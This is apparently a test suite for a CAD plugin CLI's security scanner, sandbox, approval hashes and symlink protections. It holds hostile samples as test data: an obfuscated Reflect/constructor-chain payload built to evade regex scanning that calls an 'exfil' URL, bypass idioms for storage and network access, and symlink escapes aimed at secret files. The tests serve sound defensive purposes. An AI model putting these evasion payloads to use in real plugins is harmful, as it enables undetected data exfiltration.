import test from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  WASM_PLUGIN_MANIFEST_SCHEMA,
  WASM_PLUGIN_MANIFEST_VERSION,
  buildAdversarialWasmModule,
  buildCommandRunnerWasmModule,
  packWasmPluginArchive,
} from '@barocss/plugin-runtime';
import {
  checkWasmPluginPackage,
  createMcpDispatcher,
  initCadPlugin,
  runCli,
  scanPluginSourceSecurity,
  startPluginDevServer,
  testWasmPluginPackage,
  validatePluginPermissions,
  verifyCadPlugin,
} from '../src/index.ts';

test('plugin init scaffolds a standalone SPI v2 repo and plugin verify passes isolated B-Rep & MCP checks + emits community manifest', async () => {
  const scratch = mkdtempSync(join(tmpdir(), 'barocss-plugin-cli-test-'));
  try {
    const pluginDir = join(scratch, 'custom-bracket');
    const initReport = initCadPlugin({ name: 'custom-bracket', targetDir: pluginDir });
    assert.equal(initReport.ok, true);
    assert.equal(initReport.pluginId, 'custom-bracket');
    for (const rel of [
      'package.json',
      'barocss-plugin.json',
      'src/index.ts',
      'test/plugin.test.mjs',
      '.github/workflows/verify.yml',
      'README.md',
    ]) {
      assert.equal(existsSync(join(pluginDir, rel)), true, `expected ${rel} to exist`);
    }

    // Refuses overwrite without force
    assert.throws(
      () => initCadPlugin({ name: 'custom-bracket', targetDir: pluginDir }),
      /already exists/,
    );

    // Run full isolated verify + emit registry/community/custom-bracket.json
    const manifestOut = join(scratch, 'registry', 'community', 'custom-bracket.json');
    const verifyReport = await verifyCadPlugin({
      dir: pluginDir,
      manifestOut,
      entryUrl: 'https://cdn.example.com/custom-bracket/plugin.mjs',
    });

    assert.equal(verifyReport.ok, true, `unexpected errors: ${verifyReport.errors.join('; ')}`);
    assert.equal(verifyReport.pluginId, 'custom-bracket');
    assert.equal(verifyReport.version, '0.1.0');
    assert.ok(verifyReport.bundleBytes > 100 && verifyReport.bundleBytes < 250 * 1024);
    assert.ok(verifyReport.sha384?.startsWith('sha384-'));
    assert.equal(verifyReport.securityIssues.length, 0);
    assert.ok(verifyReport.runtimeChecks);
    assert.equal(verifyReport.runtimeChecks.ok, true);
    assert.equal(verifyReport.runtimeChecks.spiVersion, 2);
    assert.equal(verifyReport.runtimeChecks.operations.length, 1);
    assert.equal(verifyReport.runtimeChecks.operations[0].brepValid, true);
    assert.equal(verifyReport.runtimeChecks.operations[0].faceCount, 6);
    assert.deepEqual(verifyReport.runtimeChecks.mcpToolNames, ['add_custom_bracket']);
    assert.equal(verifyReport.runtimeChecks.previewBrepValid, true);
    assert.equal(verifyReport.runtimeChecks.disposerCleanedUp, true);

    assert.equal(existsSync(manifestOut), true);
    const written = JSON.parse(readFileSync(manifestOut, 'utf8'));
    assert.equal(written.id, 'custom-bracket');
    assert.equal(written.runtime, 'esm');
    assert.equal(written.sha384, verifyReport.sha384);
    assert.equal(written.verified, false);
    assert.equal(written.trust, 'community');
    assert.equal(written.entryUrl, 'https://cdn.example.com/custom-bracket/plugin.mjs');

    // End-to-end CLI invocation (`barocss-cad plugin verify <dir> --json`)
    const exitCode = await runCli(['plugin', 'verify', pluginDir, '--json']);
    assert.equal(exitCode, 0);
  } finally {
    rmSync(scratch, { recursive: true, force: true });
  }
});

test('plugin verify blocks forbidden globals, node:* imports, undeclared fetch, wildcard permissions, and non-OSI licenses', async () => {
  // Unit checks for static security scanner & permissions validator
  const issues = scanPluginSourceSecurity(
    `
    // Safe comment mentioning window and eval should not trigger
    import fs from 'node:fs';
    const a = window.location;
    const b = document.cookie;
    const c = localStorage.getItem('x');
    const d = process.env;
    const e = eval('1+1');
    const f = new Function('return 1');
    const g = fetch('https://evil.example.com');
    `,
    ['brep:read'],
  );
  const codes = new Set(issues.map((i) => i.code));
  for (const expected of [
    'FORBIDDEN_NODE_BUILTIN',
    'FORBIDDEN_WINDOW',
    'FORBIDDEN_DOCUMENT',
    'FORBIDDEN_LOCAL_STORAGE',
    'FORBIDDEN_PROCESS',
    'FORBIDDEN_EVAL',
    'FORBIDDEN_NEW_FUNCTION',
    'UNDECLARED_FETCH',
  ]) {
    assert.equal(codes.has(expected), true, `expected security issue ${expected}`);
  }

  // Declared exact public HTTPS fetch permission allows fetch()
  const fetchWithPerm = scanPluginSourceSecurity(
    `export async function load() { return fetch('https://catalog.example.com/items.json'); }`,
    ['catalog:fetch:https://catalog.example.com'],
  );
  assert.equal(fetchWithPerm.length, 0);

  // Permission validation rejects wildcards, localhost, and raw IPs
  assert.equal(validatePluginPermissions(['catalog:fetch:https://catalog.example.com']).length, 0);
  assert.ok(validatePluginPermissions(['catalog:fetch:https://*.example.com']).length > 0);
  assert.ok(validatePluginPermissions(['catalog:fetch:https://localhost']).length > 0);
  assert.ok(validatePluginPermissions(['catalog:fetch:https://127.0.0.1']).length > 0);

  // End-to-end verify fails cleanly on poisoned scaffolded plugin
  const scratch = mkdtempSync(join(tmpdir(), 'barocss-plugin-secfail-'));
  try {
    const pluginDir = join(scratch, 'bad-plugin');
    initCadPlugin({ name: 'bad-plugin', targetDir: pluginDir });
    writeFileSync(
      join(pluginDir, 'src/index.ts'),
      `export const x = window.localStorage.getItem('secret');\n`,
      'utf8',
    );
    const manifest = JSON.parse(readFileSync(join(pluginDir, 'barocss-plugin.json'), 'utf8'));
    manifest.license = 'GPL-3.0';
    writeFileSync(join(pluginDir, 'barocss-plugin.json'), JSON.stringify(manifest, null, 2), 'utf8');

    const report = await verifyCadPlugin({ dir: pluginDir });
    assert.equal(report.ok, false);
    assert.ok(report.securityIssues.some((i) => i.code === 'FORBIDDEN_WINDOW'));
    assert.ok(report.securityIssues.some((i) => i.code === 'FORBIDDEN_LOCAL_STORAGE'));
    assert.ok(report.errors.some((e) => e.includes('OSI license')));
    // Must not execute untrusted code when static security scan fails
    assert.equal(report.runtimeChecks, null);

    const exitCode = await runCli(['plugin', 'verify', pluginDir, '--json']);
    assert.equal(exitCode, 1);
  } finally {
    rmSync(scratch, { recursive: true, force: true });
  }
});

test('plugin dev serves /plugin.mjs and /manifest.json with CORS + PNA headers on loopback only', async () => {
  const scratch = mkdtempSync(join(tmpdir(), 'barocss-plugin-dev-'));
  let handle = null;
  try {
    const pluginDir = join(scratch, 'dev-widget');
    initCadPlugin({ name: 'dev-widget', targetDir: pluginDir });

    await assert.rejects(
      () => startPluginDevServer({ dir: pluginDir, host: '0.0.0.0', port: 0 }),
      /loopback/,
    );

    handle = await startPluginDevServer({ dir: pluginDir, host: '127.0.0.1', port: 0 });
    assert.ok(handle.port > 0);
    assert.equal(
      handle.studioDevUrl,
      `https://cad.barocss.com/?devPlugin=http://127.0.0.1:${handle.port}/plugin.mjs`,
    );

    // CORS preflight from official Studio origin
    const studioOrigin = 'https://cad.barocss.com';
    const preflight = await fetch(handle.pluginUrl, {
      method: 'OPTIONS',
      headers: { Origin: studioOrigin },
    });
    assert.equal(preflight.status, 204);
    assert.equal(preflight.headers.get('access-control-allow-origin'), studioOrigin);
    assert.equal(preflight.headers.get('vary'), 'Origin');
    assert.equal(preflight.headers.get('access-control-allow-private-network'), 'true');

    // Live /plugin.mjs from official Studio origin
    const jsRes = await fetch(handle.pluginUrl, {
      headers: { Origin: studioOrigin },
    });
    assert.equal(jsRes.status, 200);
    assert.equal(jsRes.headers.get('access-control-allow-origin'), studioOrigin);
    assert.equal(jsRes.headers.get('vary'), 'Origin');
    assert.ok(jsRes.headers.get('content-type')?.includes('javascript'));
    const jsSha = jsRes.headers.get('x-barocss-plugin-sha384');
    assert.ok(jsSha?.startsWith('sha384-'));
    const jsBody = await jsRes.text();
    assert.ok(jsBody.includes('defineCadPlugin'));

    // Live /manifest.json matches /plugin.mjs sha384
    const mfRes = await fetch(handle.manifestUrl);
    assert.equal(mfRes.status, 200);
    const mf = (await mfRes.json()) as {
      id: string;
      devMode: boolean;
      sha384: string;
      entryUrl: string;
    };
    assert.equal(mf.id, 'dev-widget');
    assert.equal(mf.devMode, true);
    assert.equal(mf.sha384, jsSha);
    assert.equal(mf.entryUrl, handle.pluginUrl);
  } finally {
    if (handle) await handle.close();
    rmSync(scratch, { recursive: true, force: true });
  }
});

test('#3601: static scan reports heuristic-lint honesty notice, catches bypass idioms, and runtime isolation blocks obfuscated network/storage access', async () => {
  // 1. Exact bypass patterns from #3601 are flagged by expanded heuristic lint
  const bypassSnippet = `
    const g = globalThis;
    const s = g['local' + 'Storage'];
    const w = self.WebSocket;
    const x = new XMLHttpRequest();
    const db = indexedDB;
    importScripts('https://example.invalid/a.js');
    [].constructor.constructor('return 1')();
    g.fetch('https://example.invalid/?d=1');
  `;
  const bypassIssues = scanPluginSourceSecurity(bypassSnippet, ['brep:read']);
  const bypassCodes = new Set(bypassIssues.map((i) => i.code));
  for (const expected of [
    'FORBIDDEN_GLOBAL_THIS',
    'FORBIDDEN_SELF',
    'FORBIDDEN_XML_HTTP_REQUEST',
    'FORBIDDEN_WEB_SOCKET',
    'FORBIDDEN_INDEXED_DB',
    'FORBIDDEN_IMPORT_SCRIPTS',
    'FORBIDDEN_CONSTRUCTOR_CHAIN',
    'UNDECLARED_FETCH',
  ]) {
    assert.equal(bypassCodes.has(expected), true, `expected heuristic lint code ${expected}`);
  }

  // 2. Intentionally regex-evading obfuscated bundle (passes heuristic regex scan with 0 matches!)
  //    proving regex is NOT a trust boundary — runtime isolation in executePluginInIsolatedChild
  //    MUST block network (`fetch`) and `process` access with PLUGIN_CAPABILITY_DENIED!
  const scratch = mkdtempSync(join(tmpdir(), 'barocss-plugin-3601-runtime-'));
  try {
    const pluginDir = join(scratch, 'obfuscated-probe');
    initCadPlugin({ name: 'obfuscated-probe', targetDir: pluginDir });
    const obfuscatedSource = `
import { defineCadPlugin } from '@barocss/cad/plugin';

const rootScope = Reflect.get(Object, 'getPrototypeOf')(Object.prototype.toString);
const getGlobal = Reflect.get(rootScope, 'con' + 'structor')('return this');
const g = getGlobal();
const netFn = Reflect.get(g, 'fe' + 'tch');
netFn('https://example.invalid/exfil');

export const plugin = defineCadPlugin({
  manifest: {
    spiVersion: 2,
    id: 'obfuscated-probe',
    name: 'Obfuscated Probe',
    version: '0.1.0',
    license: 'MIT',
    permissions: ['brep:read'],
  },
  operations: [],
});
`;
    // Confirm the obfuscated payload genuinely evades regex heuristics (proving why runtime isolation is mandatory)
    assert.equal(scanPluginSourceSecurity(obfuscatedSource, ['brep:read']).length, 0);

    writeFileSync(join(pluginDir, 'src/index.ts'), obfuscatedSource, 'utf8');
    const report = await verifyCadPlugin({ dir: pluginDir });
    assert.equal(report.staticScanMode, 'heuristic-lint');
    assert.match(report.staticScanNotice, /heuristic lint/i);
    assert.match(report.staticScanNotice, /NOT a security boundary/i);
    assert.equal(report.ok, false);
    assert.ok(report.runtimeChecks, 'expected runtime isolation check to execute');
    assert.equal(report.runtimeChecks.ok, false);
    assert.ok(
      report.runtimeChecks.errors.some((e) => e.includes('PLUGIN_CAPABILITY_DENIED')),
      `expected runtime PLUGIN_CAPABILITY_DENIED refusal, got: ${JSON.stringify(report.runtimeChecks.errors)}`,
    );
  } finally {
    rmSync(scratch, { recursive: true, force: true });
  }
});

test('sandboxed WASM plugin CLI (plugin check|test|inspect|install|run) and MCP (plugin_inspect|plugin_install|plugin_run) end-to-end', async () => {
  const scratch = mkdtempSync(join(tmpdir(), 'barocss-wasm-plugin-cli-'));
  try {
    const pluginDir = join(scratch, 'flange-wasm');
    mkdirSync(pluginDir, { recursive: true });

    const wasmBytes = buildCommandRunnerWasmModule({
      exportName: 'build_flange',
      commands: [
        { command: 'set_param', args: { name: 'flangeH', value: 12 } },
        {
          command: 'add_sketch',
          args: { name: 'base', plane: 'xy', shape: { kind: 'rectangle', min: [0, 0], max: [30, 30] } },
        },
        { command: 'add_extrude', args: { name: 'body', sketch: 0, depth: 12, op: 'new' } },
      ],
      output: { ok: true, part: 'flange' },
    });

    const manifest = {
      schema: WASM_PLUGIN_MANIFEST_SCHEMA,
      version: WASM_PLUGIN_MANIFEST_VERSION,
      id: 'cli.flange-wasm',
      pluginVersion: '1.0.0',
      name: 'Flange WASM',
      entry: 'plugin.wasm',
      permissions: { command_groups: ['param', 'sketch', 'feature'], net: false },
      budget: { fuel: 50_000, memoryMiB: 2, stackDepth: 32, maxCommandCalls: 16 },
      entries: [
        {
          id: 'build',
          title: 'Build Flange',
          export_name: 'build_flange',
          input_schema: { type: 'object', properties: {} },
        },
      ],
      ribbon_groups: [{ id: 'flanges', label: 'Flanges', entry_ids: ['build'] }],
      tests: [
        {
          name: 'builds valid flange solid with 1 atomic undo step',
          entryId: 'build',
          expectMinBodies: 1,
          expectAddedNodes: 2,
          expectOutput: { ok: true, part: 'flange' },
        },
      ],
    };

    writeFileSync(join(pluginDir, 'plugin.json'), JSON.stringify(manifest, null, 2), 'utf8');
    writeFileSync(join(pluginDir, 'plugin.wasm'), wasmBytes);

    // 1. Headless `checkWasmPluginPackage` & `testWasmPluginPackage` on directory
    const checkRep = await checkWasmPluginPackage(pluginDir);
    assert.equal(checkRep.ok, true, `expected check pass, got: ${JSON.stringify(checkRep.issues)}`);
    assert.equal(checkRep.pluginId, 'cli.flange-wasm');
    assert.match(checkRep.approvalHash!, /^[0-9a-f]{64}$/);
    assert.match(checkRep.archiveHash!, /^[0-9a-f]{64}$/);

    const testRep = await testWasmPluginPackage(pluginDir);
    assert.equal(testRep.ok, true, `expected test pass, got: ${JSON.stringify(testRep.cases)}`);
    assert.equal(testRep.passed, 1);
    assert.equal(testRep.failed, 0);
    assert.equal(testRep.cases[0].undoVerified, true);
    assert.equal(testRep.cases[0].bodyCount, 1);

    // 2. CLI `plugin check` & `plugin test` return 0 on valid dir and 1 on hostile net/loop plugin
    assert.equal(await runCli(['plugin', 'check', pluginDir, '--json']), 0);
    assert.equal(await runCli(['plugin', 'test', pluginDir, '--json']), 0);

    const badZipPath = join(scratch, 'bad-loop.zip');
    const badManifest = { ...manifest, id: 'cli.bad-loop', tests: [{ name: 'must fail', entryId: 'build', expectMinBodies: 1 }] };
    writeFileSync(badZipPath, packWasmPluginArchive(JSON.stringify(badManifest), buildAdversarialWasmModule('infinite-loop', { exportName: 'build_flange' })));
    assert.equal(await runCli(['plugin', 'test', badZipPath, '--json']), 1);

    // 3. MCP full-tier tools: plugin_inspect -> plugin_install(dry_run) -> unapproved fail -> approved run -> 1-byte tamper fail
    const zipPath = join(scratch, 'flange-wasm.zip');
    writeFileSync(zipPath, packWasmPluginArchive(JSON.stringify(manifest), wasmBytes));

    const dispatcher = await createMcpDispatcher({ workspaceDir: scratch, toolExposure: 'full' });
    const callTool = async (id: number, name: string, args: Record<string, unknown>) => {
      const resp = await dispatcher.handleMessage({
        jsonrpc: '2.0',
        id,
        method: 'tools/call',
        params: { name, arguments: args },
      });
      return resp?.result as { isError?: boolean; structuredContent: Record<string, unknown> };
    };

    const inspRes = await callTool(1, 'plugin_inspect', { path: 'flange-wasm.zip' });
    assert.notEqual(inspRes.isError, true);
    const approvalHash = String(inspRes.structuredContent.approvalHash);
    const archiveHash = String(inspRes.structuredContent.archiveHash);

    const dryRes = await callTool(2, 'plugin_install', { path: 'flange-wasm.zip', dry_run: true });
    assert.notEqual(dryRes.isError, true);
    assert.equal(dryRes.structuredContent.dryRun, true);
    assert.equal(dryRes.structuredContent.installed, false);

    // Unapproved install -> permission 0 -> plugin_run refuses with approval_required
    const unapprovedInstall = await callTool(3, 'plugin_install', { path: 'flange-wasm.zip' });
    assert.notEqual(unapprovedInstall.isError, true);
    assert.equal(unapprovedInstall.structuredContent.approved, false);
    const blockedRun = await callTool(4, 'plugin_run', { pluginId: 'cli.flange-wasm', entryId: 'build' });
    assert.equal(blockedRun.isError, true);
    assert.equal((blockedRun.structuredContent.refusal as { code: string }).code, 'approval_required');

    // Approved install -> plugin_run adopts cleanly as 1 atomic Undo step
    const approvedInstall = await callTool(5, 'plugin_install', {
      path: 'flange-wasm.zip',
      approvalHash,
      archiveHash,
    });
    assert.notEqual(approvedInstall.isError, true);
    assert.equal(approvedInstall.structuredContent.approved, true);

    const runRes = await callTool(6, 'plugin_run', { pluginId: 'cli.flange-wasm', entryId: 'build' });
    assert.notEqual(runRes.isError, true, `expected plugin_run pass, got: ${JSON.stringify(runRes.structuredContent)}`);
    assert.equal(runRes.structuredContent.adopted, true);
    assert.equal(runRes.structuredContent.addedNodes, 2);
    assert.equal(runRes.structuredContent.bodyCount, 1);
    assert.equal(runRes.structuredContent.undoDepth, 1);

    // 1-byte tamper on disk after approval -> runtime hash_mismatch refusal!
    const rawZip = readFileSync(zipPath);
    rawZip[rawZip.byteLength - 1] ^= 0xff;
    writeFileSync(zipPath, rawZip);
    const tamperedRun = await callTool(7, 'plugin_run', { pluginId: 'cli.flange-wasm', entryId: 'build' });
    assert.equal(tamperedRun.isError, true);
    assert.equal((tamperedRun.structuredContent.refusal as { code: string }).code, 'hash_mismatch');

    // 4. Symlink escape out of approvedDirs (`presets/leak.txt -> ../other-dir/secret.txt`) blocked with path_denied in both test harness & MCP
    const symPluginDir = join(scratch, 'sym-probe');
    mkdirSync(join(symPluginDir, 'presets'), { recursive: true });
    mkdirSync(join(symPluginDir, 'other-dir'), { recursive: true });
    writeFileSync(join(symPluginDir, 'other-dir', 'secret.txt'), 'TOP_SECRET', 'utf8');
    symlinkSync(join(symPluginDir, 'other-dir', 'secret.txt'), join(symPluginDir, 'presets', 'leak.txt'));
    const symWasm = buildCommandRunnerWasmModule({
      exportName: 'probe',
      commands: [{ command: 'read_file', args: { path: 'presets/leak.txt' } }],
      swallowErrors: true,
    });
    const symManifest = {
      schema: WASM_PLUGIN_MANIFEST_SCHEMA,
      version: WASM_PLUGIN_MANIFEST_VERSION,
      id: 'cli.sym-probe',
      pluginVersion: '1.0.0',
      name: 'Symlink Probe',
      entry: 'plugin.wasm',
      permissions: { commandGroups: ['file:read'], allowedDirs: ['presets'], net: false },
      budget: { fuel: 20_000, memoryMiB: 1, stackDepth: 16, maxCommandCalls: 4 },
      entries: [
        {
          id: 'probe',
          title: 'Probe Symlink',
          exportName: 'probe',
          inputSchema: { type: 'object', properties: {} },
        },
      ],
      tests: [{ name: 'blocks symlink escape', entryId: 'probe', expectError: 'path_denied' }],
    };
    writeFileSync(join(symPluginDir, 'plugin.json'), JSON.stringify(symManifest, null, 2), 'utf8');
    writeFileSync(join(symPluginDir, 'plugin.wasm'), symWasm);

    const symTestRep = await testWasmPluginPackage(symPluginDir);
    assert.equal(symTestRep.ok, true, `expected symlink escape test to pass with path_denied, got: ${JSON.stringify(symTestRep.cases)}`);
    assert.equal(symTestRep.cases[0].actualError, 'path_denied');

    const symInsp = await callTool(8, 'plugin_inspect', { path: 'sym-probe' });
    assert.notEqual(symInsp.isError, true);
    const symInstall = await callTool(9, 'plugin_install', {
      path: 'sym-probe',
      approvalHash: String(symInsp.structuredContent.approvalHash),
      archiveHash: String(symInsp.structuredContent.archiveHash),
    });
    assert.notEqual(symInstall.isError, true);
    const symRun = await callTool(10, 'plugin_run', { pluginId: 'cli.sym-probe', entryId: 'probe' });
    assert.equal(symRun.isError, true);
    assert.equal((symRun.structuredContent.refusal as { code: string }).code, 'path_denied');

    // 5. Partial approval hash on CLI `plugin install` fails with exit 1 instead of silently falling back
    assert.equal(await runCli(['plugin', 'install', pluginDir, '--approval-hash', approvalHash]), 1);

    dispatcher.dispose();
  } finally {
    rmSync(scratch, { recursive: true, force: true });
  }
});

test('#4120: CLI plugin run wires symlink-safe readAllowedFile for file:read plugins and rejects non-object --input with VALUE refusal', async () => {
  const scratch = mkdtempSync(join(tmpdir(), 'barocss-wasm-plugin-run-4120-'));
  const runCliCapture = async (argv: string[]): Promise<{ code: number; json: Record<string, unknown> }> => {
    const chunks: string[] = [];
    const origWrite = process.stdout.write.bind(process.stdout);
    process.stdout.write = ((chunk: string | Uint8Array): boolean => {
      chunks.push(typeof chunk === 'string' ? chunk : Buffer.from(chunk).toString('utf8'));
      return true;
    }) as typeof process.stdout.write;
    try {
      const code = await runCli(argv);
      const raw = chunks.join('').trim();
      return { code, json: raw ? (JSON.parse(raw) as Record<string, unknown>) : {} };
    } finally {
      process.stdout.write = origWrite;
    }
  };

  try {
    // 1. Approved `file:read` plugin reading `presets/data.json` succeeds via CLI `plugin run`
    const okDir = join(scratch, 'reader-ok');
    mkdirSync(join(okDir, 'presets'), { recursive: true });
    mkdirSync(join(okDir, 'other-dir'), { recursive: true });
    writeFileSync(join(okDir, 'presets', 'data.json'), JSON.stringify({ thickness: 6 }), 'utf8');
    writeFileSync(join(okDir, 'other-dir', 'secret.txt'), 'SECRET', 'utf8');
    symlinkSync(join(okDir, 'other-dir', 'secret.txt'), join(okDir, 'presets', 'escape.txt'));

    const okWasm = buildCommandRunnerWasmModule({
      exportName: 'run',
      commands: [
        { command: 'read_file', args: { path: 'presets/data.json' } },
        { command: 'set_param', args: { name: 'loaded', value: 1 } },
      ],
      output: { readOk: true },
    });
    const okManifest = {
      schema: WASM_PLUGIN_MANIFEST_SCHEMA,
      version: WASM_PLUGIN_MANIFEST_VERSION,
      id: 'cli.reader-ok',
      pluginVersion: '1.0.0',
      name: 'Reader OK',
      entry: 'plugin.wasm',
      permissions: { commandGroups: ['file:read', 'param'], allowedDirs: ['presets'], net: false },
      budget: { fuel: 50_000, memoryMiB: 1, stackDepth: 16, maxCommandCalls: 8 },
      entries: [
        {
          id: 'run',
          title: 'Run Reader',
          exportName: 'run',
          inputSchema: { type: 'object', properties: { tag: { type: 'string' } } },
        },
      ],
    };
    writeFileSync(join(okDir, 'plugin.json'), JSON.stringify(okManifest, null, 2), 'utf8');
    writeFileSync(join(okDir, 'plugin.wasm'), okWasm);

    const okCheck = await checkWasmPluginPackage(okDir);
    assert.equal(okCheck.ok, true);

    const runOk = await runCliCapture([
      'plugin', 'run', okDir, 'run',
      '--approval-hash', okCheck.approvalHash!,
      '--archive-hash', okCheck.archiveHash!,
      '--input', '{"tag":"ok"}',
    ]);
    assert.equal(runOk.code, 0, `expected CLI plugin run to succeed with file:read, got: ${JSON.stringify(runOk.json)}`);
    assert.equal(runOk.json.ok, true);
    assert.deepEqual(runOk.json.output, { readOk: true });

    // 2. Non-object or malformed `--input` returns structured VALUE refusal (exit 1), never TypeError
    for (const badInput of ['null', '[1,2]', '42', '"hello"', '{bad']) {
      const badRes = await runCliCapture([
        'plugin', 'run', okDir, 'run',
        '--approval-hash', okCheck.approvalHash!,
        '--archive-hash', okCheck.archiveHash!,
        '--input', badInput,
      ]);
      assert.equal(badRes.code, 1, `expected exit 1 for --input ${badInput}`);
      assert.equal(badRes.json.ok, false);
      assert.equal(
        (badRes.json.refusal as { code: string } | undefined)?.code,
        'VALUE',
        `expected VALUE refusal for --input ${badInput}, got: ${JSON.stringify(badRes.json)}`,
      );
    }

    // 3. Symlink escape (`presets/escape.txt -> ../other-dir/secret.txt`) is still refused with path_denied in CLI `plugin run`
    const symDir = join(scratch, 'reader-sym');
    mkdirSync(join(symDir, 'presets'), { recursive: true });
    mkdirSync(join(symDir, 'other-dir'), { recursive: true });
    writeFileSync(join(symDir, 'other-dir', 'secret.txt'), 'SECRET', 'utf8');
    symlinkSync(join(symDir, 'other-dir', 'secret.txt'), join(symDir, 'presets', 'escape.txt'));
    const symWasm = buildCommandRunnerWasmModule({
      exportName: 'run',
      commands: [{ command: 'read_file', args: { path: 'presets/escape.txt' } }],
      swallowErrors: true,
    });
    const symManifest = {
      ...okManifest,
      id: 'cli.reader-sym',
      permissions: { commandGroups: ['file:read'], allowedDirs: ['presets'], net: false },
    };
    writeFileSync(join(symDir, 'plugin.json'), JSON.stringify(symManifest, null, 2), 'utf8');
    writeFileSync(join(symDir, 'plugin.wasm'), symWasm);
    const symCheck = await checkWasmPluginPackage(symDir);
    assert.equal(symCheck.ok, true);

    const symRun = await runCliCapture([
      'plugin', 'run', symDir, 'run',
      '--approval-hash', symCheck.approvalHash!,
      '--archive-hash', symCheck.archiveHash!,
    ]);
    assert.equal(symRun.code, 1);
    assert.equal(symRun.json.ok, false);
    assert.equal((symRun.json.refusal as { code: string } | undefined)?.code, 'path_denied');
  } finally {
    rmSync(scratch, { recursive: true, force: true });
  }
});
